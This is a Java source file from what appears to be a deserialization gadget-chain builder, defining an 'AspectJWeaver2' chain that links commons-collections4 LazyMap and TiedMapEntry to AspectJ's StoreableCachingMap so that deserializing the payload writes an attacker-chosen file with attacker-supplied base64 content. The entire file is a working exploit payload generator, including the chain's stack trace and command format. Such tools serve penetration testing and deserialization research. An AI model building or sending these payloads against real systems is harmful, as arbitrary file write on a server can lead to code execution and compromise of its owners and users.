package org.ses.gadgetbuilder.chains1;

import org.apache.commons.codec.binary.Base64;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.keyvalue.TiedMapEntry;
import org.apache.commons.collections4.map.LazyMap;

import org.ses.gadgetbuilder.annotations.Authors;
import org.ses.gadgetbuilder.annotations.Dependencies;
import org.ses.gadgetbuilder.annotations.Impact;
import org.ses.gadgetbuilder.chains.main.GadgetChain;
import org.ses.gadgetbuilder.chains.main.TrampolineConnector;
import org.ses.gadgetbuilder.chains.trampolines.noparam.HashCodeTrampoline;
import org.ses.gadgetbuilder.util.Reflections;

import java.lang.reflect.Constructor;
import java.util.Map;

/**
 * Copy of the AspectJWeaver gadget chain that uses commons-collections4 instead of commons-collections to reach Map.put
 */
@Dependencies({"org.aspectj:aspectjweaver:1.9.2", "commons-collections:commons-collections:4.0"})
@Authors({ Authors.JANG, Authors.BK })
@Impact(Impact.FileWrite)
public class AspectJWeaver2 extends GadgetChain<HashCodeTrampoline> {

    public AspectJWeaver2(HashCodeTrampoline _trampoline) {
        super(_trampoline);
    }

    @Override
    protected TrampolineConnector createPayload(String command) throws Exception {
        int sep = command.lastIndexOf(':');
        String[] parts = command.split(":");
        String filename = parts[0];
        byte[] content = Base64.decodeBase64(parts[1]);

        Constructor ctor = Reflections.getFirstCtor("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
        Object simpleCache = ctor.newInstance(".", 12);
        Transformer ct = new ConstantTransformer(content);
        Map lazyMap = LazyMap.lazyMap((Map)simpleCache, ct);
        TiedMapEntry entry = new TiedMapEntry(lazyMap, filename);

        return new TrampolineConnector(entry);
    }

    @Override
    protected void postProcessPayload() throws Exception {

    }

    @Override
    protected String getStackTrace() {
        return "org.apache.commons.collections4.keyvalue.TiedMapEntry.hashCode()\n" +
                "org.apache.commons.collections4.keyvalue.TiedMapEntry.getValue()\n" +
                "org.apache.commons.collections4.map.LazyMap.get()\n" +
                "org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap.put()\n" +
                "org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap.writeToPath()\n" +
                "java.io.FileOutputStream.write()";
    }

    @Override
    protected String getCommandFormat() {
        return "<filename>:<base64 Object>";
    }


}
